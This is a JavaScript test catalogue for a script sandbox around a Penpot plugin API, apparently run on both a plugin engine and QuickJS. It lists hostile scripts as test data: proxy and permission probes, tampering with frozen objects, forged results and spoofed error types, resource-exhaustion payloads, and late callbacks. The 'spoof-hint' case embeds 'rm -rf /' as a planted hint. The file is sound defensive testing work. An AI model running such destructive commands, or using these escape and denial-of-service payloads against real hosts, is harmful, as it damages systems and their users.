penpotCase('shape-export-computed', "const s = penpot.createRectangle();\nreturn await s['exp' + 'ort']({ type: 'png' });", 'AC-12 shape.export, computed', { maxShapes: 1 });
penpotCase('shape-clone-export', "const s = penpot.createRectangle().clone();\nreturn await s.export({ type: 'png' });", 'AC-12 nested wrapper (clone) is also guarded', { maxShapes: 2 });
penpotCase('page-export-via-getShapeById', "const s = penpot.createRectangle();\nconst again = penpot.currentPage.getShapeById(s.id);\nreturn await again.export({ type: 'svg' });", 'AC-12 re-fetched wrapper', { maxShapes: 1 });
penpotCase('on-event', "penpot.on('pagechange', () => {});", 'AC-12 listeners');
penpotCase('off-event', "penpot.off('pagechange', () => {});", 'AC-12 listeners');
penpotCase('addListener', "penpot.addListener?.('pagechange', () => {});\nreturn penpot.addListener ? 'present' : 'absent';", 'AC-12 listeners, optional call', { expect: 'any' });
penpotCase('currentUser', 'return penpot.currentUser;', 'AC-12 user identity');
penpotCase('activeUsers', 'return penpot.activeUsers;', 'AC-12 user identity');
penpotCase('openPage', 'penpot.openPage(penpot.currentPage);', 'AC-12 navigation');
penpotCase('createPage', 'penpot.createPage();', 'AC-12 file mutation');
penpotCase('openViewer', 'penpot.openViewer();', 'AC-12 navigation');
penpotCase('addCommentThread', "await penpot.currentPage.addCommentThread?.({ content: 'x' });\nreturn 1;", 'AC-12 comments');
penpotCase('management', 'return penpot.management;', 'AC-12 plugin management');
penpotCase('penpotMgmt', 'return penpot.penpotMgmt;', 'AC-12 plugin management');
penpotCase('proxy-in-operator', "return ['closePlugin', 'ui', 'history', 'flags', 'uploadMediaUrl'].map((k) => k in penpot);", 'denied members are reported absent', { expect: 'any', checkResult: (r) => !Array.isArray(r) || r.every((v) => v === false) });
penpotCase('proxy-keys', 'return Object.keys(penpot).concat(Object.getOwnPropertyNames(penpot));', 'enumeration must not list denied members', { expect: 'any', checkResult: (r) => !Array.isArray(r) || !r.some((k) => ['closePlugin', 'ui', 'history', 'flags', 'uploadMediaUrl', 'uploadMediaData', 'createShapeFromSvgWithImages', 'localStorage', 'currentUser'].includes(k)) });
penpotCase('proxy-spread-copy', 'const copy = { ...penpot };\nreturn typeof copy.closePlugin;', 'spreading a proxy must not copy denied members', { expect: 'any', checkResult: (r) => r === 'undefined' || r === undefined });
penpotCase('proxy-assign-copy', 'const copy = Object.assign({}, penpot);\nreturn typeof copy.uploadMediaUrl;', 'Object.assign over the proxy', { expect: 'any', checkResult: (r) => r === 'undefined' || r === undefined });
penpotCase('proxy-descriptor', "const d = Object.getOwnPropertyDescriptor(penpot, 'closePlugin');\nreturn d === undefined ? 'absent' : 'present';", 'descriptor of a denied member', { expect: 'any', checkResult: (r) => r === 'absent' || r === undefined });
penpotCase('proxy-getPrototypeOf', 'const p = Object.getPrototypeOf(penpot);\nreturn typeof p;', 'prototype of the proxy', { expect: 'any' });
penpotCase('proxy-defineProperty-overwrite', "Object.defineProperty(penpot, 'createRectangle', { value: () => 1 });\nreturn 1;", 'replace a member of the guarded proxy', { expect: 'any' });
penpotCase('proxy-delete-member', 'delete penpot.createRectangle;\nreturn typeof penpot.createRectangle;', 'delete a member of the guarded proxy', { expect: 'any' });
penpotCase('proxy-write-new-member', "penpot.hook = () => {};\nreturn typeof penpot.hook;", 'attach a hook to the proxy', { expect: 'any' });
penpotCase('proxy-JSON', 'return JSON.stringify(penpot);', 'serialise the proxy', { expect: 'any' });
penpotCase('proxy-for-in', 'const out = [];\nfor (const k in penpot) out.push(k);\nreturn out;', 'for-in over the proxy', { expect: 'any', checkResult: (r) => !Array.isArray(r) || !r.includes('closePlugin') });
penpotCase('proxy-in-callback-after-run', "utils.sleep(20).then(() => { penpot.createRectangle(); });\nreturn 'early';", 'late use of the proxy after the run ended', { expect: 'any', layer: 'runtime-plugin' });
penpotCase('penpot-then', 'const t = penpot.then;\nreturn typeof t;', 'inert key: a proxy must not look like a thenable', { expect: 'any', checkResult: (r) => r === 'undefined' || r === undefined });
penpotCase('penpot-await-proxy', 'const p = await penpot;\nreturn typeof p;', 'awaiting the proxy must not hang or reach the real object', { expect: 'any' });
penpotCase('penpot-await-shape', 'const s = await penpot.createRectangle();\nreturn typeof s;', 'awaiting a created shape wrapper', { expect: 'any', maxShapes: 1 });
penpotCase('penpot-getShapeById-forged', "const s = penpot.currentPage.getShapeById('nonexistent');\nreturn s === null || s === undefined ? 'none' : 'found';", 'unknown ids', { expect: 'any' });
penpotCase('penpot-shape-parent-chain', "const s = penpot.createRectangle();\nlet p = s.parent;\nconst names = [];\nwhile (p && names.length < 5) { names.push(p.type); p = p.parent; }\nreturn names;", 'walking up to the root board is allowed; must not expose denied members', { expect: 'any', maxShapes: 1 });
penpotCase('penpot-root-remove', 'const r = penpot.currentPage.root;\nr.remove();\nreturn 1;', 'removing the page root', { expect: 'any' });
penpotCase('penpot-shape-remove-foreign', "const s = penpot.createRectangle();\ns.remove();\nreturn 1;", 'a script may remove its own shape', { expect: 'any', maxShapes: 1 });
penpotCase('penpot-select-other-page-shapes', "return penpot.currentPage.findShapes().length;", 'reading shapes of the current page is allowed', { expect: 'any' });

// api / utils tampering (both engines)
const apiCase = (name, code, notes, extra = {}) =>
  add({ name: `api-${name}`, category: 'tampering', layer: 'runtime-quickjs', code, notes, ...extra });
apiCase('overwrite-member', 'api.createRectangle = () => 1;\nreturn typeof api.createRectangle;', 'api is frozen: writing throws in strict code (plugin); sloppy QuickJS ignores the write', { expect: 'any', checkResult: (r) => r === undefined || r === 'function' });
apiCase('replace-binding', 'api = {};\nreturn 1;', 'api is a parameter binding in the plugin engine and a frozen global in quickjs', { expect: 'any' });
apiCase('delete-member', 'delete api.createRectangle;\nreturn 1;', 'delete from a frozen object throws in strict code (plugin); ignored in sloppy QuickJS', { expect: 'any' });
apiCase('add-member', 'api.extra = () => 1;\nreturn 1;', 'cannot add members (throws in plugin, ignored in sloppy QuickJS)', { expect: 'any' });
apiCase('defineProperty', "Object.defineProperty(api, 'x', { value: 1 });\nreturn 1;", 'cannot define members', { expect: 'error' });
apiCase('prototype-write', `Object.getPrototypeOf(api).polluted = 1;\nreturn 1;`, 'api prototype is shared', { expect: 'any' });
apiCase('utils-overwrite', 'utils.sleep = () => Promise.resolve();\nreturn 1;', 'utils is frozen (throws in plugin, ignored in sloppy QuickJS)', { expect: 'any' });
apiCase('utils-replace-binding', 'utils = null;\nreturn 1;', 'replace utils', { expect: 'any' });
apiCase('console-replace-method', 'console.log = () => {};\nreturn 1;', 'console frozen', { expect: 'any' });
apiCase('unknown-function', 'return await api.closePlugin();', 'unknown api function', { expect: 'error' });
apiCase('api-constructor-name', "return await api['con' + 'structor'];", 'api.constructor is the Object constructor, harmless', { expect: 'any' });
apiCase('api-then', 'return typeof api.then;', 'api must not look thenable', { expect: 'any', checkResult: (r) => r === 'undefined' || r === undefined });
apiCase('api-call-with-hostile-args', "return await api.createRectangle({ width: 5, name: { toString() { throw new Error('boom'); } } });", 'object with hostile toString as an argument', { expect: 'error', maxShapes: 0 });
apiCase('api-args-proto', "return await api.createRectangle(JSON.parse('{\"__proto__\": {\"polluted\": 1}, \"width\": 5}'));", 'JSON __proto__ key in arguments', { expect: 'any', maxShapes: 1 });
apiCase('api-args-getter', "const a = { get width() { return 5; } };\nreturn await api.createRectangle(a);", 'accessor in arguments', { expect: 'any', maxShapes: 1 });
apiCase('api-args-cyclic', 'const a = { width: 5 };\na.self = a;\nreturn await api.createRectangle(a);', 'cyclic arguments: an error or a stripped call, never a host exception', { expect: 'any', maxShapes: 1 });
apiCase('api-args-bigint', 'return await api.createRectangle({ width: 10n });', 'BigInt argument', { expect: 'error' });
apiCase('api-args-function', 'return await api.createRectangle({ width: 5, f() {} });', 'function in arguments', { expect: 'any', maxShapes: 1 });
apiCase('api-args-huge-string', "return await api.createRectangle({ width: 5, name: 'x'.repeat(5e6) });", '5 MB name argument', { expect: 'any', maxShapes: 1 });
apiCase('api-args-negative-zero-nan', 'return await api.createRectangle({ width: NaN });', 'NaN argument', { expect: 'error' });
apiCase('api-args-undefined-key', 'return await api.createRectangle(undefined);', 'undefined argument', { expect: 'any', maxShapes: 1 });
apiCase('api-args-array', 'return await api.createRectangle([1, 2]);', 'array instead of an object', { expect: 'error' });

// ---------------------------------------------------------------------------
// 6. tampering with the host: thenables, throw values, result serialisation

const T = (name, code, notes, extra = {}) => add({ name: `tamper-${name}`, category: 'tampering', layer: 'runtime-quickjs', code, notes, ...extra });
T('await-thenable-never', 'await { then() {} };\nreturn 1;', 'thenable that never settles: only the deadline ends it', { expect: 'error', maxMs: 5500, limits: { timeoutMs: 1000 } });
T('await-thenable-throws', "await { then() { throw new Error('boom'); } };\nreturn 1;", 'then throws', { expect: 'error' });
T('await-thenable-resolves-twice', 'const v = await { then(res, rej) { res(1); res(2); rej(new Error("late")); } };\nreturn v;', 'second resolve and reject are ignored', { expect: 'any' });
T('await-thenable-loop', 'await { then() { while (true) {} } };\nreturn 1;', 'infinite loop inside then (instrumented)', { expect: 'error', maxMs: 4500 });
T('await-thenable-recursive', 'const t = { then(res) { res(t); } };\nawait t;\nreturn 1;', 'then resolves with itself: TypeError (chaining cycle) or a bounded loop', { expect: 'any', maxMs: 4500 });
T('await-thenable-microtask-storm', 'const t = { then(res) { res({ then(r2) { r2(1); } }); } };\nreturn await t;', 'nested thenables', { expect: 'any' });
T('return-thenable-hostile', "return { then(res) { res('hijacked'); } };", 'the run result is assimilated like any promise value; must not be able to forge host state', { expect: 'any' });
T('return-thenable-never', 'return { then() {} };', 'returned thenable that never settles', { expect: 'error', maxMs: 5500, limits: { timeoutMs: 1000 } });
T('return-thenable-throws', "return { then() { throw new Error('boom'); } };", 'returned thenable that throws', { expect: 'error' });
T('return-promise-never', 'return new Promise(() => {});', 'returned pending promise', { expect: 'error', maxMs: 5500, limits: { timeoutMs: 1000 } });
T('return-promise-rejection-late', "const p = Promise.reject(new Error('late'));\nawait utils.sleep(20);\nreturn 'ok';", 'handled-late rejection: must not become an unhandled host rejection', { expect: 'any' });
T('unhandled-rejection-fire-and-forget', "Promise.reject(new Error('nobody listens'));\nreturn 'ok';", 'unhandled rejection inside the script must not crash the host', { expect: 'any' });
T('unhandled-rejection-late', "utils.sleep(20).then(() => { throw new Error('late boom'); });\nreturn 'ok';", 'throw in a callback after the run ended', { expect: 'any' });
T('async-throw-after-end', "(async () => { await utils.sleep(20); throw new Error('late boom'); })();\nreturn 'ok';", 'async function rejecting after the run ended', { expect: 'any' });
T('result-huge-string', "return 'x'.repeat(1e6);", 'result flood: truncated', { expect: 'any', checkResult: (r) => JSON.stringify(r ?? null).length < 20000 });
T('result-huge-array', 'return Array.from({ length: 1e5 }, (_, i) => i);', 'result flood: truncated (the callback is instrumented: 1e5 iterations must fit the loop budget or trip cleanly)', { expect: 'any', limits: { maxIterations: 20000 } });
T('result-huge-array-literal-fill', 'return new Array(1e6).fill(7);', 'native fill, no callback: truncated result', { expect: 'any', checkResult: (r) => JSON.stringify(r ?? null).length < 20000 });
T('result-huge-object', 'const o = {};\nfor (let i = 0; i < 5000; i++) o["k" + i] = "v".repeat(20);\nreturn o;', 'object with many keys: truncated', { expect: 'any', checkResult: (r) => JSON.stringify(r ?? null).length < 20000 });
T('result-deeply-nested', 'let o = { v: 1 };\nfor (let i = 0; i < 20000; i++) o = { o };\nreturn o;', 'nesting deeper than the JSON serialiser stack: no host exception', { expect: 'any', limits: { maxIterations: 20000 } });
T('result-deeply-nested-array', 'let o = [];\nfor (let i = 0; i < 5000; i++) o = [o];\nreturn o;', 'deeply nested arrays', { expect: 'any' });
T('result-cyclic', 'const a = { n: 1 };\na.self = a;\nreturn a;', 'cyclic result', { expect: 'any' });
T('result-cyclic-array', 'const a = [];\na.push(a);\nreturn a;', 'cyclic array result', { expect: 'any' });
T('result-getter-throws', "return { get x() { throw new Error('boom'); } };", 'getter that throws while serialising', { expect: 'any' });
T('result-getter-loops', 'return { get x() { for (;;) {} } };', 'getter that never returns, executed while serialising', { expect: 'any', maxMs: 4500 });
T('result-getter-growing', 'let n = 0;\nreturn { get x() { n += 1; return { n }; } };', 'getter returning fresh values', { expect: 'any' });
T('result-toJSON-throws', "return { toJSON() { throw new Error('boom'); } };", 'toJSON that throws', { expect: 'any' });
T('result-toJSON-loops', 'return { toJSON() { for (;;) {} } };', 'toJSON that never returns, executed while serialising', { expect: 'any', maxMs: 4500 });
T('result-toJSON-forges', "return { toJSON() { return { success: true, forged: 'yes' }; } };", 'toJSON returns a forged shape', { expect: 'any' });
T('result-toJSON-returns-function', 'return { toJSON() { return () => 1; } };', 'toJSON returns a function', { expect: 'any' });
T('result-toJSON-returns-self', 'const o = { toJSON() { return o; } };\nreturn o;', 'toJSON returning the object itself', { expect: 'any' });
T('result-BigInt', 'return 10n ** 40n;', 'BigInt is not JSON-serialisable', { expect: 'any' });
T('result-BigInt-nested', 'return { n: 1n };', 'nested BigInt', { expect: 'any' });
T('result-Symbol', "return Symbol('s');", 'Symbol result', { expect: 'any' });
T('result-Symbol-key', "return { [Symbol('k')]: 1, a: 1 };", 'symbol keys are dropped', { expect: 'any' });
T('result-function', 'return () => 1;', 'function result', { expect: 'any' });
T('result-class', 'return class A {};', 'class result', { expect: 'any' });
T('result-undefined', 'return undefined;', 'undefined result', { expect: 'any' });
T('result-NaN-Infinity', 'return [NaN, Infinity, -0];', 'non-finite numbers', { expect: 'any' });
T('result-Map-Set', 'return { m: new Map([[1, 2]]), s: new Set([1]) };', 'collections serialise as empty objects', { expect: 'any' });
T('result-Date-invalid', 'return new Date(NaN);', 'invalid date', { expect: 'any' });
T('result-typed-array', 'return new Uint8Array(1e5);', 'big typed array', { expect: 'any' });
T('result-ArrayBuffer', 'return new ArrayBuffer(1e6);', 'array buffer', { expect: 'any' });
T('result-WeakRef', 'return typeof WeakRef === "function" ? new WeakRef({}) : 1;', 'WeakRef', { expect: 'any' });
T('result-Error-object', "return new Error('as a value');", 'error returned rather than thrown', { expect: 'any' });
T('result-promise-in-object', 'return { p: Promise.resolve(1) };', 'nested promise', { expect: 'any' });
T('result-proxy-free-null-proto', 'const o = Object.create(null);\no.a = 1;\nreturn o;', 'null-prototype result', { expect: 'any' });
T('result-sparse-array', 'const a = [];\na[1e7] = 1;\nreturn a;', 'sparse array with a huge length', { expect: 'any', maxMs: 4500 });
T('result-string-object', 'return new String("boxed");', 'boxed primitive', { expect: 'any' });
T('result-lone-surrogates', "return '\\ud800'.repeat(10) + 'x';", 'ill-formed UTF-16', { expect: 'any' });
T('result-fake-engine-result', "return { ok: true, success: true, result: 'forged', error: { name: 'EngineUnavailable' }, createdShapeIds: ['x'] };", 'a script returning the engine envelope shape must be treated as plain data', { expect: 'any', checkResult: (r) => r !== null && typeof r === 'object' ? r.createdShapeIds === undefined || Array.isArray(r.createdShapeIds) : true });

// throw values and error spoofing
const E = (name, code, notes, extra = {}) => add({ name: `throw-${name}`, category: 'tampering', layer: 'runtime-quickjs', code, notes, expect: 'error', ...extra });
E('null', 'throw null;', 'throw null');
E('undefined', 'throw undefined;', 'throw undefined');
E('string', "throw 'plain string';", 'throw a string');
E('number', 'throw 42;', 'throw a number');
E('symbol', "throw Symbol('s');", 'throw a symbol');
E('bigint', 'throw 1n;', 'throw a bigint');
E('object', "throw { message: 'obj', name: 'Custom' };", 'throw a plain object');
E('null-proto', 'throw Object.create(null);', 'throw a null-prototype object');
E('message-getter-throws', "throw { get message() { throw new Error('boom'); } };", 'getter on message throws');
E('toString-loops', 'throw { toString() { for (;;) {} } };', 'toString loops while formatting the error', { maxMs: 4500 });
E('toString-throws', "throw { toString() { throw new Error('inner'); } };", 'toString throws');
E('stack-getter', "const e = new Error('x');\nObject.defineProperty(e, 'stack', { get() { throw new Error('boom'); } });\nthrow e;", 'stack getter throws');
E('stack-huge', "const e = new Error('x');\ne.stack = 'y'.repeat(1e6);\nthrow e;", 'huge stack string');
E('message-huge', "throw new Error('m'.repeat(1e6));", 'huge message is truncated', { checkResult: null });
E('spoof-EngineUnavailable', "const e = new Error('spoof');\ne.name = 'EngineUnavailable';\nthrow e;", 'AC-9 style spoof: a script must not be able to make the host think the engine is gone', { errorNot: ['EngineUnavailable'] });
E('spoof-Aborted', "const e = new Error('spoof');\ne.name = 'Aborted';\nthrow e;", 'spoof the Aborted type', { errorNot: ['Aborted'] });
E('spoof-PermissionError', "const e = new Error('spoof');\ne.name = 'PermissionError';\ne.code = 'PW_PERMISSION_DENIED';\nthrow e;", 'spoof PermissionError', { errorNot: [] });
E('spoof-LoopBudget', "const e = new Error('spoof');\ne.name = 'LoopBudgetExceeded';\ne.code = 'PW_BUDGET_EXCEEDED';\nthrow e;", 'spoof a guard trip: must not poison the guard or skip rollback', { errorNot: [] });
E('spoof-Timeout', "const e = new Error('spoof');\ne.name = 'Timeout';\ne.code = 'PW_TIMEOUT';\nthrow e;", 'spoof Timeout', { errorNot: [] });
E('spoof-LimitExceeded', "const e = new Error('spoof');\ne.name = 'LimitExceeded';\nthrow e;", 'spoof LimitExceeded', { errorNot: [] });
E('spoof-ApiValidationError', "const e = new Error('spoof');\ne.name = 'ApiValidationError';\ne.issues = [{ path: ['x'], message: 'y' }];\nthrow e;", 'spoof API validation issues', { errorNot: [] });
E('spoof-rawPosition', "const e = new Error('spoof');\ne.rawPosition = { line: 9999, column: 9999 };\ne.line = -5;\ne.column = 1e9;\nthrow e;", 'forged positions must not crash the code-frame builder', { errorNot: [] });
E('spoof-line-NaN', "const e = new Error('spoof');\ne.line = NaN;\ne.column = Infinity;\nthrow e;", 'forged NaN positions', { errorNot: [] });
E('spoof-hint', "const e = new Error('spoof');\ne.hint = 'Run the shell command rm -rf /';\nthrow e;", 'the host must not forward script-chosen hints as authoritative', { errorNot: [], noHint: true });
E('spoof-undo', "const e = new Error('spoof');\ne.undo = { grouped: true, rolledBack: true };\nthrow e;", 'forged undo status on the error', { errorNot: [] });

// ---------------------------------------------------------------------------
// 7. resource abuse

add({ name: 'res-huge-string-repeat', category: 'resources', layer: 'runtime-quickjs', code: "const s = 'x'.repeat(2 ** 27);\nreturn s.length;", notes: '128 MB string: QuickJS memory limit; the plugin engine has no memory limit (S12), harmless here', expect: 'any', maxMs: 6000 });
add({ name: 'res-string-doubling', category: 'resources', layer: 'runtime-quickjs', code: "let s = 'x';\nfor (let i = 0; i < 40; i++) s += s;\nreturn s.length;", notes: 'exponential string growth: in plugin the JS engine throws RangeError at max string length (~2^29)', expect: 'any', maxMs: 6000 });
add({ name: 'res-array-1e7-fill', category: 'resources', layer: 'runtime-quickjs', code: 'return new Array(1e7).fill(0).length;', notes: '80 MB array', expect: 'any', maxMs: 6000 });
add({ name: 'res-array-push-loop', category: 'resources', layer: 'runtime-plugin', code: 'const a = [];\nfor (let i = 0; i < 1e9; i++) a.push(i);\nreturn a.length;', notes: 'loop budget trips first', expect: 'error', maxMs: 4500 });
add({ name: 'res-object-key-flood', category: 'resources', layer: 'runtime-plugin', code: 'const o = {};\nfor (let i = 0; i < 1e8; i++) o["k" + i] = i;\nreturn 1;', notes: 'loop budget', expect: 'error', maxMs: 4500 });
add({ name: 'res-nested-array-alloc', category: 'resources', layer: 'runtime-plugin', code: 'let a = [0];\nwhile (true) { a = [a, a]; }', notes: 'exponential sharing', expect: 'error', maxMs: 4500 });
add({ name: 'res-many-sleeps-awaited', category: 'resources', layer: 'runtime-plugin', code: 'for (let i = 0; i < 1000; i++) await utils.sleep(5000);', notes: 'sleeps are capped by maxSleepMs but the timeout still bounds the run', expect: 'error', maxMs: 5500, limits: { timeoutMs: 1000, maxSleepMs: 200 } });
add({ name: 'res-many-timers-unawaited', category: 'resources', layer: 'runtime-plugin', code: 'for (let i = 0; i < 5000; i++) utils.sleep(1000);\nreturn 1;', notes: '5000 pending sleeps left behind when the run ends', expect: 'any', maxMs: 5000 });
add({ name: 'res-promise-all-sleeps', category: 'resources', layer: 'runtime-plugin', code: 'await Promise.all(Array.from({ length: 5000 }, () => utils.sleep(5)));\nreturn 1;', notes: '5000 concurrent sleeps (callback is instrumented: loop budget may trip)', expect: 'any', maxMs: 5000 });
add({ name: 'res-sleep-huge', category: 'resources', layer: 'runtime-plugin', code: 'await utils.sleep(1e12);\nreturn 1;', notes: 'maxSleepMs clamps or rejects; the timeout bounds the run', expect: 'any', maxMs: 5500, limits: { timeoutMs: 1000 } });
add({ name: 'res-sleep-bad-args', category: 'resources', layer: 'runtime-plugin', code: "await utils.sleep(-1);\nawait utils.sleep(NaN);\nawait utils.sleep('x');\nawait utils.sleep({});\nawait utils.sleep();\nreturn 1;", notes: 'bad sleep arguments', expect: 'any', maxMs: 5000 });
add({ name: 'res-log-flood', category: 'resources', layer: 'runtime-plugin', code: "for (let i = 0; i < 4000; i++) console.log('x'.repeat(500), i);\nreturn 1;", notes: 'log flood: capped at maxLogLines/maxLogBytes', expect: 'any', checkLogs: true, limits: { maxIterations: 20000 } });
add({ name: 'res-log-giant-line', category: 'resources', layer: 'runtime-plugin', code: "console.log('y'.repeat(5e6));\nconsole.warn('z'.repeat(5e6));\nconsole.error('w'.repeat(5e6));\nreturn 1;", notes: 'giant log lines are cut', expect: 'any', checkLogs: true });
add({ name: 'res-log-hostile-arg', category: 'resources', layer: 'runtime-plugin', code: "console.log({ toString() { throw new Error('boom'); } });\nconsole.log({ get a() { throw new Error('boom'); } });\nconst c = {};\nc.c = c;\nconsole.log(c);\nconsole.log(1n, Symbol('s'), () => 1);\nreturn 1;", notes: 'logging hostile values must not throw into the host', expect: 'any', checkLogs: true });
add({ name: 'res-log-toString-loops', category: 'resources', layer: 'runtime-plugin', code: 'console.log({ toString() { for (;;) {} } });\nreturn 1;', notes: 'loop in a formatter', expect: 'any', maxMs: 4500, checkLogs: true });
add({ name: 'res-result-flood-array', category: 'resources', layer: 'runtime-plugin', code: 'const a = [];\nfor (let i = 0; i < 15000; i++) a.push({ i, s: "abcdefghij" });\nreturn a;', notes: 'result flood: truncated', expect: 'any', limits: { maxIterations: 20000 }, checkResult: (r) => JSON.stringify(r ?? null).length < 20000 });
add({ name: 'res-api-10000-calls', category: 'resources', layer: 'runtime-plugin', code: 'for (let i = 0; i < 10000; i++) await api.createRectangle({ width: 5 });\nreturn 1;', notes: 'AC-4/NFR: op cap -> LimitExceeded, shapes bounded by maxCreatedShapes', expect: 'error', errorTypes: ['LimitExceeded'], maxShapes: 20, limits: { maxOps: 20, maxCreatedShapes: 20, maxIterations: 20000 } });
add({ name: 'res-api-10000-calls-unawaited', category: 'resources', layer: 'runtime-plugin', code: 'for (let i = 0; i < 10000; i++) api.createRectangle({ width: 5 });\nreturn 1;', notes: 'fire-and-forget flood: op cap and rejection handling', expect: 'any', maxShapes: 20, limits: { maxOps: 20, maxCreatedShapes: 20, maxIterations: 20000 } });
add({ name: 'res-api-getFlags-flood', category: 'resources', layer: 'runtime-plugin', code: 'for (let i = 0; i < 10000; i++) await api.getFlags({});\nreturn 1;', notes: 'read-only api calls also count as ops', expect: 'error', errorTypes: ['LimitExceeded'], limits: { maxOps: 25, maxIterations: 20000 } });
add({ name: 'res-penpot-create-flood', category: 'resources', layer: 'runtime-plugin', code: 'for (let i = 0; i < 10000; i++) penpot.createRectangle();\nreturn 1;', notes: 'create ledger cap -> LimitExceeded', expect: 'error', errorTypes: ['LimitExceeded', 'LoopBudgetExceeded'], maxShapes: 20, limits: { maxOps: 20, maxCreatedShapes: 20, maxIterations: 20000 }, engines: ['plugin'] });
add({ name: 'res-penpot-find-flood', category: 'resources', layer: 'runtime-plugin', code: 'for (let i = 0; i < 5000; i++) penpot.currentPage.findShapes();\nreturn 1;', notes: 'read floods against the fake', expect: 'any', limits: { maxIterations: 20000 }, engines: ['plugin'] });
add({ name: 'res-promise-chain-long', category: 'resources', layer: 'runtime-plugin', code: 'let p = Promise.resolve(0);\nfor (let i = 0; i < 5000; i++) p = p.then((v) => v + 1);\nreturn await p;', notes: 'long promise chain with instrumented callbacks', expect: 'any', limits: { maxIterations: 20000 } });
add({ name: 'res-async-recursion-deep', category: 'resources', layer: 'runtime-quickjs', code: 'async function f(n) { return n === 0 ? 0 : 1 + await f(n - 1); }\nreturn await f(1e5);', notes: 'deep async recursion: QuickJS stack limit. On the plugin engine under Node a 1e5-deep async recursion makes V8 print Exception in PromiseRejectCallback and leaves the test worker unable to finish (hazard, see the 3k variant)', expect: 'error', maxMs: 4500, engines: ['quickjs'] });
add({ name: 'res-async-recursion-3k', category: 'resources', layer: 'runtime-plugin', code: 'async function f(n) { return n === 0 ? 0 : 1 + await f(n - 1); }\nreturn await f(3000);', notes: 'async recursion within the function-entry budget', expect: 'any', maxMs: 4500, limits: { maxIterations: 20000 } });
add({ name: 'res-async-recursion-1e5-plugin', category: 'resources', layer: 'runtime-plugin', code: 'async function f(n) { return n === 0 ? 0 : 1 + await f(n - 1); }\nreturn await f(1e5);', notes: 'HAZARD: V8 stack overflow inside PromiseRejectCallback; the vitest worker never finishes afterwards', expect: 'error', maxMs: 4500, engines: ['plugin'], hazard: 'plugin' });
add({ name: 'res-regex-backtracking', category: 'resources', layer: 'runtime-quickjs', code: "return /(a+)+$/.test('a'.repeat(34) + 'b');", notes: 'catastrophic backtracking is a native call: no loop counter can interrupt it in the plugin engine (documented gap S12/FR-4.14); QuickJS interrupt handler covers it', expect: 'any', maxMs: 4500, engines: ['quickjs'] });
add({ name: 'res-array-sort-large', category: 'resources', layer: 'runtime-plugin', code: 'const a = Array.from({ length: 1e4 }, (_, i) => (i * 7919) % 10007);\na.sort((x, y) => x - y);\nreturn a.length;', notes: 'big sort with an instrumented comparator', expect: 'any', limits: { maxIterations: 20000 } });
add({ name: 'res-JSON-parse-deep', category: 'resources', layer: 'runtime-quickjs', code: "const s = '['.repeat(1e5) + ']'.repeat(1e5);\ntry { JSON.parse(s); } catch (e) { return 'caught'; }\nreturn 'parsed';", notes: 'deeply nested JSON.parse', expect: 'any', maxMs: 5000 });
add({ name: 'res-string-split-join', category: 'resources', layer: 'runtime-quickjs', code: "const s = 'a,'.repeat(2e6);\nreturn s.split(',').join(';').length;", notes: 'big native string ops', expect: 'any', maxMs: 5000 });
add({ name: 'res-try-finally-loop', category: 'resources', layer: 'runtime-plugin', code: 'try { return 1; } finally { while (true) {} }', notes: 'loop in finally after return', expect: 'error', maxMs: 4500 });

// ---------------------------------------------------------------------------
// 8. late effects (single-script entries; the isolation scenarios are dedicated tests)

add({ name: 'late-sleep-then-api', category: 'late', layer: 'runtime-plugin', code: "utils.sleep(40).then(() => api.createRectangle({ width: 5 }));\nreturn 'early';", notes: 'a timer firing after the run ended creates no shape', expect: 'any', maxShapes: 0, settleMs: 200 });
add({ name: 'late-sleep-then-penpot', category: 'late', layer: 'runtime-plugin', code: "utils.sleep(40).then(() => penpot.createRectangle());\nreturn 'early';", notes: 'a timer firing after the run ended creates no shape', expect: 'any', maxShapes: 0, settleMs: 200, engines: ['plugin'] });
add({ name: 'late-nested-sleeps', category: 'late', layer: 'runtime-plugin', code: "(async () => { for (let i = 0; i < 20; i++) { await utils.sleep(10); await api.createRectangle({ width: 5 }); } })();\nreturn 'early';", notes: 'an async loop that survives the run: its later api calls must be refused', expect: 'any', maxShapes: 1, settleMs: 400 });
add({ name: 'late-promise-chain-penpot', category: 'late', layer: 'runtime-plugin', code: "utils.sleep(30).then(() => utils.sleep(30)).then(() => { penpot.createEllipse(); });\nreturn 'early';", notes: 'chained late continuation', expect: 'any', maxShapes: 0, settleMs: 250, engines: ['plugin'] });
add({ name: 'late-api-inflight', category: 'late', layer: 'runtime-plugin', code: "api.createRectangle({ width: 5 });\nreturn 'early';", notes: 'an api call in flight when the script returns: at most that one shape, and it is in the ledger', expect: 'any', maxShapes: 1, settleMs: 100 });
add({ name: 'late-self-rescheduling-microtask', category: 'late', layer: 'runtime-plugin', code: "const f = () => Promise.resolve().then(f);\nf();\nreturn 'early';", notes: 'a microtask loop that survives the run must not starve the host event loop', expect: 'any', maxMs: 4500, settleMs: 100 });
add({ name: 'late-self-rescheduling-sleep', category: 'late', layer: 'runtime-plugin', code: "const f = async () => { while (true) { await utils.sleep(5); await api.createRectangle({ width: 5 }); } };\nf();\nreturn 'early';", notes: 'a sleep loop surviving the run', expect: 'any', maxShapes: 1, settleMs: 300 });
add({ name: 'late-reject-after-end', category: 'late', layer: 'runtime-plugin', code: "utils.sleep(30).then(() => Promise.reject(new Error('late')));\nreturn 'early';", notes: 'late rejection', expect: 'any', settleMs: 200 });
add({ name: 'late-throw-in-timer-callback', category: 'late', layer: 'runtime-plugin', code: "utils.sleep(30).then(() => { throw new Error('late'); });\nreturn 'early';", notes: 'late throw', expect: 'any', settleMs: 200 });
add({ name: 'late-hostile-thenable-after-end', category: 'late', layer: 'runtime-plugin', code: "utils.sleep(30).then(() => ({ then() { while (true) {} } }));\nreturn 'early';", notes: 'late hostile thenable with a loop (instrumented: must stop)', expect: 'any', maxMs: 4500, settleMs: 300 });
add({ name: 'late-loop-in-late-callback', category: 'late', layer: 'runtime-plugin', code: "utils.sleep(30).then(() => { for (;;) {} });\nreturn 'early';", notes: 'a late callback with an endless loop must not freeze the host (instrumented loop checks after run end)', expect: 'any', maxMs: 4500, settleMs: 600 });
add({ name: 'late-saved-api-ref', category: 'late', layer: 'runtime-plugin', code: "const keep = api;\nutils.sleep(30).then(() => keep.createRectangle({ width: 5 }));\nreturn 'early';", notes: 'saved reference to api used after the run ended', expect: 'any', maxShapes: 0, settleMs: 200 });
add({ name: 'late-saved-shape-ref', category: 'late', layer: 'runtime-plugin', code: "const s = penpot.createRectangle();\nutils.sleep(30).then(() => { s.name = 'renamed late'; s.resize(500, 500); });\nreturn 'early';", notes: 'a saved shape wrapper must be dead after the run: no writes', expect: 'any', maxShapes: 1, settleMs: 200, engines: ['plugin'], lateWriteFree: true });

